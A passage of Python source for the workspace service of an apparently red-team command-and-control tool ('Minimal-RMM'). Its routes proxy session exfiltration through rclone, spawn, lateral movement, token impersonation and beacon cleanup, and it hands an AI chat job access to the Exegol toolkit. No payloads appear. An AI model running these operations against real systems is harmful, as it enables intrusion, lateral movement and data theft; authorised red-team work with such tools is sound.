                return 503, {"error": "workspace_tun_start_failed", "detail": str(exc)}, "application/json"
            response = dict(payload) if isinstance(payload, dict) else {}
            response.update({"tun": local, "workspace_local": True})
            return 200, response, "application/json"
        if len(parts) == 3 and parts[0] == "sessions" and parts[2] == "exfil":
            session = self._local_session(parts[1])
            if not session:
                return 404, {"error": "session_not_found"}, "application/json"
            remote_path = str(body.get("remote_path") or "").strip()
            if not remote_path:
                return 400, {"error": "missing_remote_path"}, "application/json"
            profile_name = str(body.get("profile") or get_rclone_default_profile()).strip()
            dest = str(body.get("dest") or "").strip() or None
            mode = str(body.get("mode") or "auto").strip().lower()
            try:
                workspace_job, config = self._workspace_exfil_job(
                    session, remote_path, profile_name, dest, mode
                )
            except (ValueError, RcloneConfigError) as exc:
                return 503, {"error": str(exc), "rclone": self._rclone_config()}, "application/json"
            upstream_body = {
                "remote_path": remote_path,
                "profile": profile_name,
                "dest": dest,
                "mode": mode,
                "workspace_job": workspace_job,
            }
            status, payload, content_type = self._proxy("POST", path, upstream_body)
            if status != 200:
                return status, payload, content_type
            response = dict(payload) if isinstance(payload, dict) else {}
            response.update(
                {
                    "profile": profile_name,
                    "mode": mode,
                    "max_bytes": config.get("max_bytes"),
                    "rclone": config,
                    "workspace_local": True,
                }
            )
            return 200, response, "application/json"
        if len(parts) == 4 and parts[:2] == ["ai", "jobs"] and parts[3] == "cancel":
            return self._proxy("POST", path, {})
        if parts in (["ai", "chat"], ["ai", "jobs"]):
            from rmm_exegol_runtime import get_runtime
            from rmm_ai_skills import playbook_documents
            try:
                documents = playbook_documents(body.get("skill_documents"))
            except ValueError as error:
                return 400, {"error": str(error)}, "application/json"
            policy = []
            runtime = get_runtime(self.store.data_dir / "bloodhound").status()
            if runtime.get("exegol_status") != "ready":
                return 503, {"error": "exegol_workspace_not_ready", "runtime": runtime}, "application/json"
            forwarded = dict(body)
            if forwarded.get("provider", "openai") == "openai" and not (forwarded.get("api_key") or forwarded.get("openai_api_key")):
                forwarded["api_key"] = settings_getenv("OPENAI_API_KEY", "")
            # The central worker obtains these directly from the owner's runtime relay.
            for key in ("exegol_mcp_url", "exegol_mcp_token", "exegol_mcp_enabled"):
                forwarded.pop(key, None)
            skill_ids = forwarded.get("skill_ids")
            if skill_ids is not None and not isinstance(skill_ids, list):
                return 400, {"error": "invalid_skill_ids"}, "application/json"
            forwarded["exegol_mcp_enabled"] = True
            forwarded["skill_documents"] = documents
            forwarded["skill_policy"] = policy
            status, payload, content_type = self._proxy("POST", path, forwarded, timeout=30 if parts == ["ai", "jobs"] else 300)
            if parts == ["ai", "chat"] and status == 200 and isinstance(payload, dict) and payload.get("ok") and body.get("selected_session_id"):
                messages = list(body.get("messages") or [])
                reply = payload.get("message")
                if isinstance(reply, str):
                    messages.append({"role": "assistant", "content": reply, "step_state": payload.get("step_state", {})})
                self.store.save_ai_chat(str(body["selected_session_id"]), messages)
            return status, payload, content_type
        return None

    @serialize_plugin_mutation
    def patch_json(self, path: str, body: dict[str, Any]) -> tuple[int, Any, str] | None:
        """Handle local asset enablement updates or return ``None`` for proxying."""
        parts = [part for part in path[len("/api/v1/"):].split("/") if part] if path.startswith("/api/v1/") else []
        if parts == ["central", "settings"]:
            return self._central_admin_request("PATCH", "/api/v1/settings", body)
        if parts == ["settings"]:
            status, payload = settings_api(self.settings, "PATCH", body)
            return status, payload, "application/json"
        if parts and parts[0] == "embeddings":
            return 405, {"error": "method_not_allowed"}, "application/json"
        if parts == ["ui", "config"]:
            try:
                result = self.store.set_ui_state(body.get("config", body))
            except UiStateError as exc:
                return 400, {"error": "invalid_ui_state", "detail": str(exc)}, "application/json"
            return (
                200,
                {
                    "ok": True,
                    "config": result["state"],
                    "updated_at": result["updated_at"],
                    "storage": "sqlite",
                    "scope": "workspace",
                },
                "application/json",
            )
        if len(parts) == 3 and parts[0] == "assets":
            kind, name = parts[1], urllib.parse.unquote(parts[2])
        elif len(parts) == 2 and parts[0] in {"plugins", "rclone", "skills"}:
            kind, name = parts[0], urllib.parse.unquote(parts[1])
        else:
            return None
        try:
            enabled = bool(body.get("enabled"))
            if kind in {"skills", "skill"} and not Path(name).suffix:
                row = self.store.asset_store.set_flag("skills", name, enabled)
            else:
                row = self.store.asset_store.set_enabled(kind, name, enabled)
        except AssetError as exc:
            return 404, {"error": str(exc)}, "application/json"
        if kind.strip().lower() in {"plugins", "plugin"} and not self._sync_plugin_asset(row):
            return 502, {"error": "central_plugin_cache_sync_failed"}, "application/json"
        return 200, {"ok": True, "asset": row, "workspace_local": True}, "application/json"

    @serialize_plugin_mutation
    def delete_json(self, path: str) -> tuple[int, Any, str] | None:
        """Handle local history and AI deletion endpoints or return ``None``."""
        parts = [part for part in path[len("/api/v1/"):].split("/") if part] if path.startswith("/api/v1/") else []
        if len(parts) == 2 and parts[0] == "sessions":
            status, payload, content_type = self._proxy("DELETE", path)
            if status == 200 and isinstance(payload, dict) and payload.get("session_id"):
                session_id = str(payload["session_id"])
                self.store.mark_session_killed(session_id)
                self.pivots.end_session(session_id)
            return status, payload, content_type
        if parts and parts[0] == "embeddings":
            return self._embedding_api("DELETE", parts)
        if len(parts) == 2 and parts[0] == "plugin-sources":
            status, payload = plugin_sources_api(self.store.asset_store.root, "DELETE", urllib.parse.unquote(parts[1]))
            return status, payload, "application/json"
        if parts == ["history"]:
            deleted, errors = self.store.clear_history()
            return 200, {"ok": True, "deleted": deleted, "errors": errors}, "application/json"
        if len(parts) == 2 and parts[0] == "history":
            ok, session_id, error = self.store.delete_history(parts[1])
            if not ok:
                return (409 if error == "session_still_active" else 404), {"error": error}, "application/json"
            return 200, {"ok": True, "session_id": session_id}, "application/json"
        if len(parts) == 4 and parts[0] == "sessions" and parts[2:4] == ["ai", "chat"]:
            status, payload, content_type = self._proxy("DELETE", path)
            if status != 200:
                return status, payload, content_type
            if not self.store.clear_ai_chat(parts[1]):
                return 404, {"error": "session_not_found"}, "application/json"
            return 200, {"ok": True, "session_id": parts[1]}, "application/json"
        if len(parts) == 3 and parts[0] == "assets":
            kind, name = parts[1], urllib.parse.unquote(parts[2])
        elif len(parts) == 2 and parts[0] in {"plugins", "rclone", "skills"}:
            kind, name = parts[0], urllib.parse.unquote(parts[1])
        else:
            kind = name = None
        if kind and name:
            if kind.strip().lower() in {"plugins", "plugin"}:
                try:
                    self.store.asset_store.set_enabled(kind, name, False)
                except AssetError:
                    return 404, {"error": "asset_not_found"}, "application/json"
                # Retain a disabled record until central acknowledges revocation.
                # Startup synchronization can retry it after a connection failure.
                if not self._sync_plugin_asset({"name": name}):
                    return 502, {"error": "central_plugin_cache_sync_failed",
                                 "detail": "Plugin disabled locally; retry deletion to confirm central revocation."}, "application/json"
            try:
                removed = self.store.asset_store.remove(kind, name)
            except AssetError:
                removed = False
            if not removed:
                return 404, {"error": "asset_not_found"}, "application/json"
            return 200, {"ok": True, "kind": kind, "name": name}, "application/json"
        return None


def operator_proxy_timeout(path: str, body: dict | None) -> float:
    """Keep workspace relay waits longer than the central operation budget."""
    options = body if isinstance(body, dict) else {}
    def seconds(key, default):
        try:
            value = float(options.get(key, default))
            return value if 1 <= value <= 3600 else default
        except (TypeError, ValueError):
            return default
    if re.fullmatch(r"/api/v1/sessions/[^/]+/(spawn|lateral)", path):
        wait = seconds("spawn_timeout", 120) if path.endswith("/spawn") else seconds("exec_timeout", 300)
        if options.get("verify", True):
            wait += seconds("register_timeout", 60) + 2 * seconds("verify_timeout", 120)
        return wait + 30
    if re.fullmatch(r"/api/v1/lateral/deployments/[^/]+/cleanup", path):
        # Mirror the central cleanup retry budget (LATERAL_CLEANUP_RETRY_TIMEOUT
        # = 150 in server_rmm.py) plus a beacon delivery margin.
        return 240
    if re.fullmatch(r"/api/v1/sessions/[^/]+/(make_token|rev2self|uid|uidx|whoami)", path):
        return seconds("timeout", 120) + 30
    if path.endswith("/exec") or path.endswith("/ai/chat") or path == "/api/v1/agent/go/build":
        return 300
    return 120 if path == "/api/v1/bloodhound" else 30


class WorkspaceRequestHandler(BaseHTTPRequestHandler):
    """HTTP adapter for the workspace-local API and static WebUI."""

    service: WorkspaceService | None = None

    def log_message(self, _format, *_args):
        """Keep the default HTTP access log quiet in Exegol terminals."""

    def _json(self, status: int, payload: Any) -> None:
        """Write a JSON response."""
        raw = json.dumps(payload, ensure_ascii=False).encode("utf-8")
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        try:
            self.wfile.write(raw)
        except BrokenPipeError:
            pass

    def _bytes(self, status: int, payload: bytes, content_type: str) -> None:
        """Write a binary or static response."""
        self.send_response(status)
        self.send_header("Content-Type", content_type)
        self.send_header("Content-Length", str(len(payload)))
        self.end_headers()
        try:
            self.wfile.write(payload)
        except BrokenPipeError:
            pass

    def _request_body(self) -> dict[str, Any]:
        """Read and decode a bounded JSON request body."""
        length = int(self.headers.get("Content-Length", "0") or 0)
        if length < 0:
            raise ValueError("invalid_content_length")
        if length > MAX_LOCAL_BODY:
            raise ValueError("payload_too_large")
        raw = self.rfile.read(length) if length else b"{}"
        value = json.loads(raw.decode(errors="replace"))
        if not isinstance(value, dict):
            raise ValueError("json_object_required")
        return value

    def _authorized(self, qs: dict[str, list[str]]) -> bool:
        """Check the workspace-local operator token."""
        return bool(self.service and self.service._local_authorized(self, qs))

    def _static(self, path: str) -> bool:
        """Serve the repository WebUI and mark it as polling-only."""
        if path in ("", "/", "/ui"):
            self.send_response(302)
            self.send_header("Location", "/ui/")
            self.end_headers()
            return True
        if path != "/ui" and not path.startswith("/ui/"):
            return False
        rel = path[len("/ui"):].lstrip("/") or "index.html"
        if rel == "workspace-config.js":
            self._bytes(200, b"window.RMM_WORKSPACE_MODE = true;\n", "application/javascript")
            return True
        if ".." in rel or rel.startswith(("/", "\\")):
            self._json(403, {"error": "forbidden"})
            return True
        file_path = (WEB_DIR / rel).resolve()
        if WEB_DIR.resolve() not in file_path.parents and file_path != WEB_DIR.resolve():
            self._json(403, {"error": "forbidden"})
            return True
        if not file_path.is_file():
            self._json(404, {"error": "not_found"})
            return True
        content_types = {
            ".html": "text/html; charset=utf-8",
            ".css": "text/css; charset=utf-8",
            ".js": "application/javascript; charset=utf-8",
            ".svg": "image/svg+xml",
        }
        self._bytes(200, file_path.read_bytes(), content_types.get(file_path.suffix.lower(), "application/octet-stream"))
        if rel == "index.html" and self.service is not None:
            # One line per WebUI page load, not per static asset, matching the
            # central server's _serve_web() connection logging.
            self.service.log(f"WebUI connection: {self.client_address[0]}", "INFO")
        return True

    def _handle(self, method: str) -> None:
        """Dispatch one local HTTP request."""
        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path
        qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=path == "/api/v1/ai/jobs")
        # The login page and its static assets must load before the browser can
        # submit an API token. Operator data and actions still require auth.
        if method == "GET" and self._static(path):
            return
        if not self._authorized(qs):
            self._json(401, {"error": "unauthorized"})
            return
        if path == "/api/v1/ws":
            self._json(426, {"error": "workspace_polling_only"})
            return
        try:
            body = self._request_body() if method in {"POST", "PATCH"} else None
        except (ValueError, json.JSONDecodeError) as exc:
            self._json(413 if str(exc) == "payload_too_large" else 400, {"error": str(exc)})
            return

        result = None
        try:
            if method == "GET":
                result = self.service.get_json(path, qs)
            elif method == "POST":
                result = self.service.post_json(path, body or {})
            elif method == "PATCH":
                result = self.service.patch_json(path, body or {})
            elif method == "DELETE":
                result = self.service.delete_json(path)
        except AssetError:
            self._json(500, {"error": "workspace_asset_store_failed"})
            return
        if result is None:
            timeout = operator_proxy_timeout(path, body)
            # Preserve operation parameters without forwarding the local login token.
            query = urllib.parse.urlencode([
                (key, value) for key, value in urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
                if key != "token"
            ])
            upstream_path = path + ("?" + query if query else "")
            status, payload, content_type = self.service._proxy(method, upstream_path, body, timeout=timeout)
            result = (status, payload, content_type)
        status, payload, content_type = result
        if status == 0:
            # Zero is an internal transport-failure sentinel, not an HTTP status.
            status = 502
        if isinstance(payload, (bytes, bytearray)):
            self._bytes(status, bytes(payload), content_type)
        else:
            self._json(status, payload)

    def do_GET(self):
        """Handle GET requests."""
        self._handle("GET")

    def do_POST(self):
        """Handle POST requests."""
        self._handle("POST")

    def do_PATCH(self):
        """Handle PATCH requests."""
        self._handle("PATCH")

    def do_DELETE(self):
        """Handle DELETE requests."""
        self._handle("DELETE")


def main() -> int:
    """Parse environment and command-line settings, then run one workspace service."""
    parser = argparse.ArgumentParser(description="Minimal-RMM per-operator workspace service")
    parser.add_argument("--config", help="Persistent workspace configuration file")
    parser.add_argument("--central-url", default=settings_getenv("RMM_C2_URL", "http://127.0.0.1:8080"))
    parser.add_argument("--workspace-id", default=settings_getenv("RMM_WORKSPACE_ID", ""))
    parser.add_argument("--workspace-token", default=settings_getenv("RMM_WORKSPACE_TOKEN", ""))
    parser.add_argument("--data-dir", default=str(DEFAULT_DATA_DIR))
    parser.add_argument("--bind", default=settings_getenv("RMM_WORKSPACE_BIND", DEFAULT_BIND))
    parser.add_argument("--port", type=int, default=int(settings_getenv("RMM_WORKSPACE_PORT", DEFAULT_PORT)))
    parser.add_argument("--local-token", default=settings_getenv("RMM_WORKSPACE_LOCAL_TOKEN", ""))
    parser.add_argument("--tun-helper", default=settings_getenv("RMM_WORKSPACE_TUN_HELPER", "tools/rmm-tun"))
    parser.add_argument("--auto-claim", action="store_true", default=settings_getenv("RMM_WORKSPACE_AUTO_CLAIM", "0").lower() in {"1", "true", "yes"})
    parser.add_argument("--poll-interval", type=float, default=float(settings_getenv("RMM_WORKSPACE_POLL_INTERVAL", "1")))
    args = parser.parse_args()
    record_flags({
        "--central-url": ("RMM_C2_URL", args.central_url),
        "--workspace-id": ("RMM_WORKSPACE_ID", args.workspace_id),
        "--workspace-token": ("RMM_WORKSPACE_TOKEN", args.workspace_token),
        "--bind": ("RMM_WORKSPACE_BIND", args.bind),
        "--port": ("RMM_WORKSPACE_PORT", args.port),
        "--local-token": ("RMM_WORKSPACE_LOCAL_TOKEN", args.local_token),
        "--tun-helper": ("RMM_WORKSPACE_TUN_HELPER", args.tun_helper),
        "--auto-claim": ("RMM_WORKSPACE_AUTO_CLAIM", args.auto_claim),
        "--poll-interval": ("RMM_WORKSPACE_POLL_INTERVAL", args.poll_interval),
    })
    if not args.workspace_id or not args.workspace_token:
        parser.error("--workspace-id and --workspace-token are required")
    service = WorkspaceService(
        central_url=args.central_url,
        workspace_id=args.workspace_id,
        workspace_token=args.workspace_token,
        data_dir=args.data_dir,
        bind=args.bind,
        port=args.port,
        local_token=args.local_token,
        tun_helper=args.tun_helper,
        auto_claim=args.auto_claim,
        poll_interval=args.poll_interval,
    )
    previous_handlers = {}
    try:
        for signum in (signal.SIGINT, signal.SIGTERM):
            previous_handlers[signum] = signal.signal(signum, lambda _signum, _frame: service.request_stop())
        service.serve_forever()
    finally:
        service.stop()
        for signum, handler in previous_handlers.items():
            signal.signal(signum, handler)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
